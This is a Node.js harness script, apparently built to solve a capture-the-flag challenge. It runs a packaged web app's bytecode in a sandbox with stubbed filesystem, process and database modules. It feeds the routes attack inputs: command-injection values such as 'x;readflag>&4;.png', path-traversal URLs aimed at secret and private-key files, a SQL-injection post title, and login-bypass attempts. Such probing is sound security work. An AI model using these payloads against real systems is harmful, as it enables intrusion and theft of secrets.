const fs = require('fs');
const path = require('path');
const { Readable } = require('stream');
const vm = require('vm');

const attempt = path.resolve(__dirname, '../../attempt-codex-04');
const probeAttempt = __dirname;
const outDir = probeAttempt;
fs.mkdirSync(outDir, { recursive: true });

const extractRoot = path.join(attempt, 'pkg_vfs_extract_all', 'whcms-web');
const manifest = JSON.parse(fs.readFileSync(path.join(extractRoot, 'manifest.json'), 'utf8'));
const byPathType = new Map();
const pathSet = new Set();
function keyFor(p, t) { return `${p}|${t}`; }
for (const row of manifest.files) {
  pathSet.add(row.path);
  byPathType.set(keyFor(row.path, row.type), row);
}

const moduleCache = new Map();
const requireLog = [];
const routeLog = [];
const appLog = [];
const dbLog = [];
const fsLog = [];
const fetchLog = [];
let capturedApp = null;

const timerLog = [];
const scheduledTasks = [];
const childProcessLog = [];
const workerThreadLog = [];
const processEventLog = [];

const realSetTimeout = global.setTimeout;
const realSetInterval = global.setInterval;
const realClearTimeout = global.clearTimeout;
const realClearInterval = global.clearInterval;

function safeBrief(v) {
  if (typeof v === 'function') return `[fn ${v.name || '<anon>'}]`;
  if (Buffer.isBuffer(v)) return `[Buffer ${v.length} ${v.toString('latin1', 0, Math.min(v.length, 120))}]`;
  if (v && typeof v === 'object') {
    const out = {};
    for (const k of Object.keys(v).slice(0, 20)) {
      const val = v[k];
      if (typeof val === 'function') out[k] = `[fn ${val.name || '<anon>'}]`;
      else if (Buffer.isBuffer(val)) out[k] = `[Buffer ${val.length}]`;
      else if (val && typeof val === 'object') out[k] = '[object]';
      else out[k] = val;
    }
    return out;
  }
  return v === undefined ? '[undefined]' : String(v);
}

function captureTimer(kind, fn, delay, args) {
  const entry = {
    id: scheduledTasks.length + 1,
    kind,
    delay: delay === undefined ? null : Number(delay),
    fnName: fn && (fn.name || '<anon>'),
    fnArity: fn && fn.length,
    args: Array.from(args || []).map(safeBrief),
    sourceHead: typeof fn === 'function' ? String(fn).slice(0, 500) : safeBrief(fn),
  };
  timerLog.push({ op: kind, entry });
  if (typeof fn === 'function') scheduledTasks.push({ ...entry, fn, rawArgs: Array.from(args || []) });
  return { __fakeTimer: true, id: entry.id, kind };
}

function installTimerCapture() {
  global.setTimeout = (fn, delay, ...args) => captureTimer('setTimeout', fn, delay, args);
  global.setInterval = (fn, delay, ...args) => captureTimer('setInterval', fn, delay, args);
  global.clearTimeout = (id) => { timerLog.push({ op: 'clearTimeout', id: safeBrief(id) }); };
  global.clearInterval = (id) => { timerLog.push({ op: 'clearInterval', id: safeBrief(id) }); };
}

function restoreTimers() {
  global.setTimeout = realSetTimeout;
  global.setInterval = realSetInterval;
  global.clearTimeout = realClearTimeout;
  global.clearInterval = realClearInterval;
}

installTimerCapture();

const realProcessOn = process.on.bind(process);
process.on = function(ev, fn) {
  processEventLog.push({ op: 'process.on', ev: String(ev), fn: fn && (fn.name || '<anon>'), sourceHead: typeof fn === 'function' ? String(fn).slice(0, 220) : safeBrief(fn) });
  return realProcessOn(ev, fn);
};

function fakeProc(kind) {
  return {
    kind,
    pid: 4242,
    stdout: { on() { return this; }, once() { return this; }, pipe() { return this; }, setEncoding() { return this; } },
    stderr: { on() { return this; }, once() { return this; }, pipe() { return this; }, setEncoding() { return this; } },
    stdin: { write() { return true; }, end() {}, on() { return this; } },
    on(ev, fn) {
      childProcessLog.push({ op: `${kind}.on`, ev: String(ev), fn: fn && (fn.name || '<anon>') });
      if (ev === 'close' || ev === 'exit') process.nextTick(() => fn && fn(0, null));
      return this;
    },
    once(ev, fn) { return this.on(ev, fn); },
    kill(sig) { childProcessLog.push({ op: `${kind}.kill`, sig: sig || null }); return true; },
  };
}

const childProcessStub = {
  exec(cmd, opts, cb) {
    if (typeof opts === 'function') { cb = opts; opts = undefined; }
    childProcessLog.push({ op: 'exec', cmd: String(cmd), opts: safeBrief(opts) });
    if (cb) process.nextTick(() => cb(null, '', ''));
    return fakeProc('exec');
  },
  execSync(cmd, opts) {
    childProcessLog.push({ op: 'execSync', cmd: String(cmd), opts: safeBrief(opts) });
    return Buffer.from('');
  },
  execFile(file, args, opts, cb) {
    if (typeof args === 'function') { cb = args; args = []; opts = undefined; }
    else if (typeof opts === 'function') { cb = opts; opts = undefined; }
    childProcessLog.push({ op: 'execFile', file: String(file), args: Array.isArray(args) ? args.map(String) : safeBrief(args), opts: safeBrief(opts) });
    if (cb) process.nextTick(() => cb(null, '', ''));
    return fakeProc('execFile');
  },
  execFileSync(file, args, opts) {
    childProcessLog.push({ op: 'execFileSync', file: String(file), args: Array.isArray(args) ? args.map(String) : safeBrief(args), opts: safeBrief(opts) });
    return Buffer.from('');
  },
  spawn(file, args, opts) {
    childProcessLog.push({ op: 'spawn', file: String(file), args: Array.isArray(args) ? args.map(String) : safeBrief(args), opts: safeBrief(opts) });
    return fakeProc('spawn');
  },
  spawnSync(file, args, opts) {
    childProcessLog.push({ op: 'spawnSync', file: String(file), args: Array.isArray(args) ? args.map(String) : safeBrief(args), opts: safeBrief(opts) });
    return { status: 0, stdout: Buffer.from(''), stderr: Buffer.from('') };
  },
  fork(file, args, opts) {
    childProcessLog.push({ op: 'fork', file: String(file), args: Array.isArray(args) ? args.map(String) : safeBrief(args), opts: safeBrief(opts) });
    return fakeProc('fork');
  },
};

const timersStub = {
  setTimeout: (...args) => global.setTimeout(...args),
  setInterval: (...args) => global.setInterval(...args),
  clearTimeout: (...args) => global.clearTimeout(...args),
  clearInterval: (...args) => global.clearInterval(...args),
  setImmediate: (...args) => {
    timerLog.push({ op: 'setImmediate', fn: args[0] && (args[0].name || '<anon>'), sourceHead: typeof args[0] === 'function' ? String(args[0]).slice(0, 260) : safeBrief(args[0]) });
    return captureTimer('setImmediate', args[0], 0, args.slice(1));
  },
  clearImmediate: (id) => { timerLog.push({ op: 'clearImmediate', id: safeBrief(id) }); },
};

const workerThreadsStub = {
  isMainThread: true,
  parentPort: null,
  workerData: null,
  Worker: class FakeWorker {
    constructor(filename, options) {
      this.filename = filename;
      this.options = options;
      workerThreadLog.push({ op: 'new Worker', filename: String(filename), options: safeBrief(options) });
    }
    on(ev, fn) { workerThreadLog.push({ op: 'Worker.on', ev: String(ev), fn: fn && (fn.name || '<anon>') }); return this; }
    once(ev, fn) { return this.on(ev, fn); }
    postMessage(msg) { workerThreadLog.push({ op: 'Worker.postMessage', msg: safeBrief(msg) }); }
    terminate() { workerThreadLog.push({ op: 'Worker.terminate' }); return Promise.resolve(0); }
  }
};

async function runScheduledOnce(limit = 12) {
  const scheduledRuns = [];
  const toRun = scheduledTasks.slice(0, limit);
  for (const task of toRun) {
    installTimerCapture();
    const before = {
      timerLog: timerLog.length,
      childProcessLog: childProcessLog.length,
      fsLog: fsLog.length,
      dbLog: dbLog.length,
      fetchLog: fetchLog.length,
      workerThreadLog: workerThreadLog.length,
    };
    let retKind = null;
    let error = null;
    try {
      const ret = task.fn(...task.rawArgs);
      retKind = ret && typeof ret.then === 'function' ? 'promise' : typeof ret;
      if (ret && typeof ret.then === 'function') await ret.catch((e) => { error = e && (e.stack || e.message) || String(e); });
    } catch (e) {
      error = e && (e.stack || e.message) || String(e);
    }
    restoreTimers();
    await new Promise((resolve) => realSetTimeout(resolve, 5));
    scheduledRuns.push({
      id: task.id,
      kind: task.kind,
      delay: task.delay,
      fnName: task.fnName,
      retKind,
      error,
      newTimerLog: timerLog.slice(before.timerLog),
      newChildProcessLog: childProcessLog.slice(before.childProcessLog),
      newFsLog: fsLog.slice(before.fsLog),
      newDbLog: dbLog.slice(before.dbLog),
      newFetchLog: fetchLog.slice(before.fetchLog),
      newWorkerThreadLog: workerThreadLog.slice(before.workerThreadLog),
    });
  }
  restoreTimers();
  return scheduledRuns;
}


function rowFile(row) {
  return path.isAbsolute(row.outfile) ? row.outfile : path.join(attempt.parents ? attempt : path.resolve(attempt, '..', '..'), row.outfile);
}

function outfilePath(row) {
  return path.isAbsolute(row.outfile) ? row.outfile : path.join(process.cwd(), row.outfile);
}

function hasFile(p) {
  return byPathType.has(keyFor(p, '0')) || byPathType.has(keyFor(p, '1'));
}

function hasJs(p) {
  return byPathType.has(keyFor(p, '0'));
}

function hasJson(p) {
  return byPathType.has(keyFor(p, '1'));
}

function readJson(p) {
  const row = byPathType.get(keyFor(p, '1'));
  if (!row) throw new Error(`no json ${p}`);
  const text = fs.readFileSync(outfilePath(row), 'utf8');
  try {
    return JSON.parse(text);
  } catch (e) {
    return text;
  }
}

function resolveAsFileOrDir(base) {
  const candidates = [base, `${base}.js`, `${base}.json`];
  for (const c of candidates) if (hasJs(c) || hasJson(c)) return c;
  if (pathSet.has(base) || byPathType.has(keyFor(base, '2')) || byPathType.has(keyFor(base, '3'))) {
    const pkgPath = `${base}/package.json`;
    if (hasJson(pkgPath)) {
      try {
        const pkg = readJson(pkgPath);
        if (pkg.main) {
          const r = resolveAsFileOrDir(path.posix.normalize(`${base}/${pkg.main}`));
          if (r) return r;
        }
      } catch (_) {}
    }
    for (const idx of [`${base}/index.js`, `${base}/index.json`]) if (hasJs(idx) || hasJson(idx)) return idx;
  }
  return null;
}

function resolvePackage(request, parent) {
  const parts = request.split('/');
  const pkg = request.startsWith('@') ? `${parts[0]}/${parts[1]}` : parts[0];
  const rest = request.startsWith('@') ? parts.slice(2).join('/') : parts.slice(1).join('/');
  let dir = path.posix.dirname(parent);
  while (dir.startsWith('/snapshot/chal')) {
    const base = path.posix.join(dir, 'node_modules', pkg, rest);
    const r = resolveAsFileOrDir(base);
    if (r) return r;
    if (dir === '/snapshot/chal') break;
    dir = path.posix.dirname(dir);
  }
  return resolveAsFileOrDir(path.posix.join('/snapshot/chal/node_modules', pkg, rest));
}

function resolveReq(request, parent) {
  if (request.startsWith('./') || request.startsWith('../')) {
    return resolveAsFileOrDir(path.posix.normalize(path.posix.join(path.posix.dirname(parent), request)));
  }
  if (request.startsWith('/snapshot/')) return resolveAsFileOrDir(request) || request;
  return resolvePackage(request, parent) || request;
}

function sha256Hex(x) {
  return require('crypto').createHash('sha256').update(String(x)).digest('hex');
}

const dbRows = {
  reader: { id: 2, username: 'reader', role: 'member', password_hash: sha256Hex('readerpw') },
  whale: { id: 1, username: 'whale', role: 'admin', password_hash: sha256Hex('whalepw') },
};
function fakeFileBody(file) {
  const s = String(file);
  if (s.endsWith('/public/assets/style.css') || s.endsWith('/public/assets/realtime.js')) return Buffer.from('asset-ok\n');
  if (s.endsWith('/views/login.html')) return Buffer.from('<form action="/login"></form>\n');
  if (s.includes('/signer_secret')) return Buffer.from('dummysecret\n');
  if (s.includes('/uov_private.json')) return Buffer.from('{"private":"dummy"}\n');
  if (s.includes('/uov_public.bin')) return Buffer.from('WHUOV10');
  if (s.includes('/whcms.sqlite')) return Buffer.from('SQLite format 3\0');
  if (s.includes('/uov-selftest.log')) return Buffer.from('selftest-ok\n');
  return Buffer.from('fake-file\n');
}
function normalizeDbArgs(args) {
  if (args[0] === dbStub) return args.slice(1);
  return args;
}
const dbStub = {
  openDb() {
    dbLog.push({ op: 'openDb' });
    return dbStub;
  },
  async get(...args) {
    const [sql, params = []] = normalizeDbArgs(args);
    dbLog.push({ op: 'get', sql: String(sql), params });
    if (/FROM users/i.test(String(sql))) return dbRows[Array.isArray(params) ? params[0] : undefined] || null;
    if (/FROM posts/i.test(String(sql))) return { id: 1, title: 'hello', body: 'body', author: 'reader', public: 1 };
    return null;
  },
  async all(...args) {
    const [sql, params = []] = normalizeDbArgs(args);
    dbLog.push({ op: 'all', sql: String(sql), params });
    if (/FROM posts/i.test(String(sql))) return [{ id: 1, title: 'hello', body: 'body', author: 'reader', public: 1 }];
    return [];
  },
  async run(...args) {
    const [sql, params = []] = normalizeDbArgs(args);
    dbLog.push({ op: 'run', sql: String(sql), params });
    return { lastID: 77, changes: 1 };
  },
  async close() {
    dbLog.push({ op: 'close' });
  },
};
dbStub.getAsync = dbStub.get;
dbStub.allAsync = dbStub.all;
dbStub.runAsync = dbStub.run;

const fakeFs = new Proxy(Object.create(fs), {
  get(target, prop) {
    if (prop === 'readFileSync') return (file, enc) => {
      fsLog.push({ op: 'readFileSync', file: String(file), enc: enc || null });
      if (String(file).includes('signer_secret')) return enc ? 'dummysecret\n' : Buffer.from('dummysecret\n');
      if (String(file).includes('uov_public.bin')) return enc ? 'WHUOV10' : Buffer.from('WHUOV10');
      if (String(file).includes('/snapshot/chal/views/login.html')) return enc ? '<form action="/login"></form>\n' : Buffer.from('<form action="/login"></form>\n');
      return fs.readFileSync(file, enc);
    };
    if (prop === 'mkdirSync') return (...args) => (fsLog.push({ op: 'mkdirSync', args: args.map(String) }), undefined);
    if (prop === 'existsSync') return (file) => (fsLog.push({ op: 'existsSync', file: String(file) }), true);
    if (prop === 'realpathSync') return (file) => {
      const real = path.posix.normalize(String(file));
      fsLog.push({ op: 'realpathSync', file: String(file), real });
      return real;
    };
    if (prop === 'readdirSync') return (dir) => (fsLog.push({ op: 'readdirSync', dir: String(dir) }), []);
    if (prop === 'renameSync') return (...args) => (fsLog.push({ op: 'renameSync', args: args.map(String) }), undefined);
    if (prop === 'copyFileSync') return (...args) => (fsLog.push({ op: 'copyFileSync', args: args.map(String) }), undefined);
    if (prop === 'writeFileSync') return (...args) => (fsLog.push({ op: 'writeFileSync', args: args.map((x) => typeof x === 'string' ? x : `[${typeof x}]`) }), undefined);
    if (prop === 'unlinkSync') return (...args) => (fsLog.push({ op: 'unlinkSync', args: args.map(String) }), undefined);
    if (prop === 'rmSync') return (...args) => (fsLog.push({ op: 'rmSync', args: args.map(String) }), undefined);
    if (prop === 'statSync') return (...args) => (fsLog.push({ op: 'statSync', args: args.map(String) }), { isFile: () => true, isDirectory: () => false, size: 12 });
    if (prop === 'stat') return (file, cb) => {
      const body = fakeFileBody(file);
      fsLog.push({ op: 'stat', file: String(file), size: body.length });
      process.nextTick(() => cb(null, { isFile: () => true, isDirectory: () => false, size: body.length, mtime: new Date(), ctime: new Date(), birthtime: new Date() }));
    };
    if (prop === 'lstat') return (file, cb) => {
      const body = fakeFileBody(file);
      fsLog.push({ op: 'lstat', file: String(file), size: body.length });
      process.nextTick(() => cb(null, { isFile: () => true, isDirectory: () => false, isSymbolicLink: () => false, size: body.length, mtime: new Date(), ctime: new Date(), birthtime: new Date() }));
    };
    if (prop === 'createReadStream') return (file, opts = {}) => {
      const body = fakeFileBody(file);
      fsLog.push({ op: 'createReadStream', file: String(file), opts });
      const r = new Readable({ read() {} });
      process.nextTick(() => { r.push(body); r.push(null); });
      return r;
    };
    if (prop in target) return target[prop];
    return undefined;
  },
});

function serverStub() {
  const s = { on() { return s; }, listen() { return s; }, close() { return s; } };
  return s;
}
const httpStub = Object.assign({}, require('http'), { createServer: () => serverStub() });
const netStub = Object.assign({}, require('net'), { createServer: () => serverStub(), connect: () => serverStub(), createConnection: () => serverStub() });

global.fetch = async (url, opts = {}) => {
  fetchLog.push({ url: String(url), opts: { method: opts.method, headers: opts.headers, body: opts.body } });
  return { ok: true, status: 200, async json() { return { token: 'FAKE.REALTIME.TOKEN' }; }, async text() { return '{"token":"FAKE.REALTIME.TOKEN"}'; } };
};

function wrapExpress(realExpress) {
  function wrappedExpress(...args) {
    const app = realExpress(...args);
    capturedApp = app;
    for (const method of ['use', 'get', 'post', 'put', 'delete', 'all']) {
      const orig = app[method].bind(app);
      app[method] = (...a) => {
        routeLog.push({ method, args: a.map((x) => typeof x === 'function' ? `[fn ${x.name || '<anon>'}]` : String(x)), rawArgs: a });
        return orig(...a);
      };
    }
    for (const method of ['set', 'engine', 'disable', 'enable', 'listen']) {
      if (typeof app[method] !== 'function') continue;
      const orig = app[method].bind(app);
      app[method] = (...a) => {
        appLog.push({ method, args: a.map((x) => typeof x === 'function' ? '[fn]' : String(x)) });
        if (method === 'listen') return serverStub();
        return orig(...a);
      };
    }
    return app;
  }
  Object.assign(wrappedExpress, realExpress);
  return wrappedExpress;
}

function requireFrom(parent, request) {
  const resolved = resolveReq(request, parent);
  requireLog.push({ from: parent, request, resolved });
  if (resolved === '/snapshot/chal/src/db.js') return dbStub;
  if (resolved === 'fs') return fakeFs;
  if (resolved === 'http') return httpStub;
  if (resolved === 'net') return netStub;
  if (resolved === 'child_process' || resolved === 'node:child_process') return childProcessStub;
  if (resolved === 'timers' || resolved === 'node:timers') return timersStub;
  if (resolved === 'worker_threads' || resolved === 'node:worker_threads') return workerThreadsStub;
  if (['crypto', 'path', 'url', 'querystring', 'events', 'buffer', 'stream', 'util', 'os', 'zlib', 'assert', 'tty', 'string_decoder', 'node:stream', 'node:events'].includes(resolved)) return require(resolved);
  if (resolved === 'express') throw new Error('express did not resolve to VFS');
  const loaded = loadAny(resolved);
  if (request === 'express') return wrapExpress(loaded);
  return loaded;
}

function loadAny(logical) {
  if (moduleCache.has(logical)) return moduleCache.get(logical).exports;
  if (hasJson(logical)) {
    const module = { exports: readJson(logical), filename: logical };
    moduleCache.set(logical, module);
    return module.exports;
  }
  if (!hasJs(logical)) throw new Error(`cannot load ${logical}`);
  const module = { exports: {}, filename: logical };
  moduleCache.set(logical, module);
  const row = byPathType.get(keyFor(logical, '0'));
  const cd = fs.readFileSync(outfilePath(row));
  const script = new vm.Script(undefined, { filename: logical, cachedData: cd, sourceless: true, displayErrors: true });
  if (script.cachedDataRejected) throw new Error(`cached rejected: ${logical}`);
  const wrapper = script.runInThisContext({ filename: logical, displayErrors: true });
  wrapper.call(module.exports, module.exports, (r) => requireFrom(logical, r), module, logical, path.posix.dirname(logical));
  return module.exports;
}

function makeRes() {
  const events = [];
  const headers = {};
  return {
    events, statusCode: 200, locals: {}, headers, headersSent: false,
    status(c) { events.push(['status', c]); this.statusCode = c; return this; },
    json(x) { events.push(['json', x]); return this; },
    send(x) { events.push(['send', x]); return this; },
    write(x) { events.push(['write', typeof x === 'string' ? x.slice(0, 300) : `[${typeof x}]`]); return true; },
    end(x) { events.push(['end', x ? (typeof x === 'string' ? x.slice(0, 500) : `[${typeof x}]`) : x]); this.headersSent = true; return this; },
    redirect(x) { events.push(['redirect', x]); return this; },
    cookie(...x) { events.push(['cookie', ...x]); return this; },
    clearCookie(...x) { events.push(['clearCookie', ...x]); return this; },
    render(...x) { events.push(['render', ...x]); return this; },
    sendFile(...x) { events.push(['sendFile', ...x]); return this; },
    setHeader(k, v) { events.push(['setHeader', k, v]); headers[String(k).toLowerCase()] = v; return this; },
    getHeader(k) { return headers[String(k).toLowerCase()]; },
    removeHeader(k) { delete headers[String(k).toLowerCase()]; },
    writeHead(c, h) { events.push(['writeHead', c, h]); this.statusCode = c; Object.assign(headers, h || {}); return this; },
    on(...x) { events.push(['on', ...x.map((v) => typeof v === 'function' ? '[fn]' : String(v))]); return this; },
    once(...x) { events.push(['once', ...x.map((v) => typeof v === 'function' ? '[fn]' : String(v))]); return this; },
    emit(...x) { events.push(['emit', ...x.map(String)]); return false; },
    removeListener(...x) { events.push(['removeListener', ...x.map((v) => typeof v === 'function' ? '[fn]' : String(v))]); return this; },
  };
}

async function invokeRoute(label, method, routePath, req, startIndex = 0) {
  const layer = capturedApp && capturedApp._router && capturedApp._router.stack.find((l) => l.route && l.route.path === routePath && l.route.methods[method]);
  if (!layer) return { label, missing: true };
  const stack = layer.route.stack.map((l) => l.handle);
  const res = makeRes();
  let i = startIndex;
  async function next(err) {
    if (err) { res.events.push(['next-error', err && (err.stack || err.message) || String(err)]); return; }
    const fn = stack[i++];
    if (!fn) return;
    try {
      const ret = fn(req, res, next);
      if (ret && typeof ret.then === 'function') await ret.catch((e) => res.events.push(['reject', e && (e.stack || e.message) || String(e)]));
    } catch (e) {
      res.events.push(['throw', e && (e.stack || e.message) || String(e)]);
    }
  }
  await next();
  return { label, statusCode: res.statusCode, events: res.events, finalUser: req.user || null, startIndex };
}

async function invokeApp(label, req) {
  if (!capturedApp) return { label, missingApp: true };
  const res = makeRes();
  await new Promise((resolve) => {
    const timer = setTimeout(() => {
      res.events.push(['timeout']);
      resolve();
    }, 500);
    try {
      capturedApp.handle(req, res, (err) => {
        clearTimeout(timer);
        if (err) res.events.push(['final-next-error', err && (err.stack || err.message) || String(err)]);
        else res.events.push(['final-next']);
        resolve();
      });
    } catch (e) {
      clearTimeout(timer);
      res.events.push(['throw', e && (e.stack || e.message) || String(e)]);
      resolve();
    }
  });
  return { label, statusCode: res.statusCode, events: res.events, finalUser: req.user || null, cookies: req.cookies || null };
}

(async () => {
  let loadError = null;
  try { loadAny('/snapshot/chal/src/server.js'); } catch (e) { loadError = e && (e.stack || e.message) || String(e); }
  restoreTimers();
  const loadScheduledTasks = scheduledTasks.map((t) => ({ id: t.id, kind: t.kind, delay: t.delay, fnName: t.fnName, fnArity: t.fnArity, args: t.args, sourceHead: t.sourceHead }));
  const scheduledRuns = await runScheduledOnce(20);
  const auth = loadAny('/snapshot/chal/src/auth.js');
  const readerSid = auth.issueSession({ id: 2, username: 'reader', role: 'member' });
  const whaleSid = auth.issueSession({ id: 1, username: 'whale', role: 'admin' });
  const mkReq = (spec) => {
    const req = Object.assign({ headers: {}, cookies: {}, body: {}, query: {}, params: {}, get(n) { return this.headers[String(n).toLowerCase()]; }, header(n) { return this.get(n); } }, spec);
    if (req.cookies && req.cookies.sid && !req.headers.cookie) req.headers.cookie = `sid=${req.cookies.sid}`;
    return req;
  };
  const runs = [];
  for (const [label, method, routePath, req] of [
    ['dashboard unauth', 'get', '/dashboard', mkReq({ cookies: {} })],
    ['dashboard reader', 'get', '/dashboard', mkReq({ cookies: { sid: readerSid } })],
    ['dashboard whale', 'get', '/dashboard', mkReq({ cookies: { sid: whaleSid } })],
    ['login empty whale', 'post', '/login', mkReq({ body: { username: 'whale', password: '' } })],
    ['login reader good', 'post', '/login', mkReq({ body: { username: 'reader', password: 'readerpw' } })],
    ['public key', 'get', '/public-key', mkReq({})],
    ['upload reader', 'post', '/upload', mkReq({ cookies: { sid: readerSid }, file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png' }, body: {} })],
    ['upload whale cmd', 'post', '/upload', mkReq({ cookies: { sid: whaleSid }, file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png' }, body: { folder: 'x;readflag>&4;.png' } })],
  ]) runs.push(await invokeRoute(label, method, routePath, req));
  for (const [label, method, routePath, req, startIndex] of [
    ['dashboard reader handler-only', 'get', '/dashboard', mkReq({ user: { id: 2, username: 'reader', role: 'member' } }), 1],
    ['dashboard whale handler-only', 'get', '/dashboard', mkReq({ user: { id: 1, username: 'whale', role: 'admin' } }), 1],
    ['upload reader handler-only', 'post', '/upload', mkReq({ user: { id: 2, username: 'reader', role: 'member' }, file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png' }, body: {} }), 2],
    ['upload whale handler-only', 'post', '/upload', mkReq({ user: { id: 1, username: 'whale', role: 'admin' }, file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png' }, body: { folder: 'x;readflag>&4;.png' } }), 2],
    ['posts reader handler-only', 'post', '/dashboard/posts', mkReq({ user: { id: 2, username: 'reader', role: 'member' }, body: { title: "t',body=(select sqlite_version()),public=1--", body: 'b', public: '1' } }), 1],
  ]) runs.push(await invokeRoute(label, method, routePath, req, startIndex));
  const appRuns = [];
  for (const [label, req] of [
    ['app dashboard unauth', mkReq({ method: 'GET', url: '/dashboard', originalUrl: '/dashboard', path: '/dashboard', headers: {} })],
    ['app dashboard reader', mkReq({ method: 'GET', url: '/dashboard', originalUrl: '/dashboard', path: '/dashboard', headers: { cookie: `sid=${readerSid}` } })],
    ['app dashboard whale', mkReq({ method: 'GET', url: '/dashboard', originalUrl: '/dashboard', path: '/dashboard', headers: { cookie: `sid=${whaleSid}` } })],
    ['app public key', mkReq({ method: 'GET', url: '/public-key', originalUrl: '/public-key', path: '/public-key', headers: {} })],
    ['app upload whale', mkReq({ method: 'POST', url: '/upload', originalUrl: '/upload', path: '/upload', headers: { cookie: `sid=${whaleSid}` }, body: { folder: 'x;readflag>&4;.png' }, file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png' } })],
    ['app login reader good query', mkReq({ method: 'GET', url: '/login?username=reader&password=readerpw', originalUrl: '/login?username=reader&password=readerpw', path: '/login', headers: {} })],
    ['app login whale empty query', mkReq({ method: 'GET', url: '/login?username=whale&password=', originalUrl: '/login?username=whale&password=', path: '/login', headers: {} })],
    ['app login whale role query', mkReq({ method: 'GET', url: '/login?username=whale&role=admin', originalUrl: '/login?username=whale&role=admin', path: '/login', headers: {} })],
    ['app asset style', mkReq({ method: 'GET', url: '/assets/style.css', originalUrl: '/assets/style.css', path: '/assets/style.css', headers: {} })],
    ['app asset dotdot login', mkReq({ method: 'GET', url: '/assets/../views/login.html', originalUrl: '/assets/../views/login.html', path: '/assets/../views/login.html', headers: {} })],
    ['app asset enc dotdot login', mkReq({ method: 'GET', url: '/assets/%2e%2e/views/login.html', originalUrl: '/assets/%2e%2e/views/login.html', path: '/assets/%2e%2e/views/login.html', headers: {} })],
    ['app asset signer secret', mkReq({ method: 'GET', url: '/assets/%2e%2e/%2e%2e/run/signer_secret', originalUrl: '/assets/%2e%2e/%2e%2e/run/signer_secret', path: '/assets/%2e%2e/%2e%2e/run/signer_secret', headers: {} })],
    ['app asset private key', mkReq({ method: 'GET', url: '/assets/%2e%2e/%2e%2e/run/uov_private.json', originalUrl: '/assets/%2e%2e/%2e%2e/run/uov_private.json', path: '/assets/%2e%2e/%2e%2e/run/uov_private.json', headers: {} })],
    ['app asset double encoded secret', mkReq({ method: 'GET', url: '/assets/%252e%252e/%252e%252e/run/signer_secret', originalUrl: '/assets/%252e%252e/%252e%252e/run/signer_secret', path: '/assets/%252e%252e/%252e%252e/run/signer_secret', headers: {} })],
  ]) appRuns.push(await invokeApp(label, req));
  const uploadMatrix = [];
  const uploadBodies = [
    {},
    { folder: 'abc' },
    { username: 'abc' },
    { name: 'abc' },
    { album: 'abc' },
    { dir: 'abc' },
    { path: 'abc' },
    { folderName: 'abc' },
    { title: 'abc' },
    { folder: 'x.png' },
    { username: 'x.png' },
    { folder: 'x;readflag>&4;.png' },
    { username: 'x;readflag>&4;.png' },
    { username: '../whale/x;readflag>&4;.png' },
    { username: '..%2fwhale%2fx;readflag>&4;.png' },
    { username: 'a/../../whale/x;readflag>&4;.png' },
    { username: '/app/uploads/whale/x;readflag>&4;.png' },
    { username: '..\\whale\\x;readflag>&4;.png' },
    { name: 'x;readflag>&4;.png' },
    { album: 'x;readflag>&4;.png' },
  ];
  let uploadIdx = 0;
  for (const body of uploadBodies) {
    uploadMatrix.push(await invokeRoute(`upload body ${uploadIdx++} ${JSON.stringify(body)}`, 'post', '/upload', mkReq({
      user: { id: 1, username: 'whale', role: 'admin' },
      file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png', destination: '/tmp' },
      body,
    }), 2));
  }
  const uploadTraversalMatrix = [];
  let travIdx = 0;
  for (const body of [
    { username: 'abc' },
    { username: 'x;readflag>&4;.png' },
    { username: '../whale/x;readflag>&4;.png' },
    { username: 'a/../../whale/x;readflag>&4;.png' },
    { username: '..%2fwhale%2fx;readflag>&4;.png' },
    { username: '..\\whale\\x;readflag>&4;.png' },
  ]) {
    uploadTraversalMatrix.push(await invokeRoute(`reader upload traversal ${travIdx++} ${JSON.stringify(body)}`, 'post', '/upload', mkReq({
      user: { id: 2, username: 'reader', role: 'member' },
      file: { originalname: 'x.png', path: '/tmp/x.png', filename: 'x.png', destination: '/tmp', buffer: Buffer.from('PNG') },
      body,
    }), 2));
  }
  const loginMatrix = [];
  for (const spec of [
    { query: { username: 'reader', password: 'readerpw' }, body: {} },
    { query: { username: 'whale', password: '' }, body: {} },
    { query: {}, body: { username: 'reader', password: 'readerpw' } },
    { query: {}, body: { username: 'whale', password: '' } },
    { query: { username: 'whale', role: 'admin' }, body: {} },
  ]) {
    loginMatrix.push(await invokeRoute(`login get ${JSON.stringify(spec)}`, 'get', '/login', mkReq(spec), 0));
  }
  const routeSummary = capturedApp && capturedApp._router ? capturedApp._router.stack.filter((l) => l.route).map((l) => ({ path: l.route.path, methods: l.route.methods, stack: l.route.stack.length })) : [];
  const report = { loadError, routeSummary, loadScheduledTasks, scheduledRuns, timerLog, childProcessLog, workerThreadLog, processEventLog, routeLog: routeLog.map((r) => ({ method: r.method, args: r.args })), appLog, runs, appRuns, uploadMatrix, uploadTraversalMatrix, loginMatrix, dbLog, fsLog, fetchLog, requireLog: requireLog.slice(0, 500) };
  fs.writeFileSync(path.join(outDir, 'report.json'), JSON.stringify(report, null, 2) + '\n');
  console.log(JSON.stringify({ loadError, routeSummary, runs, appRuns, uploadMatrix, uploadTraversalMatrix, loginMatrix, dbLog, fsLog, fetchLog }, null, 2));
})();
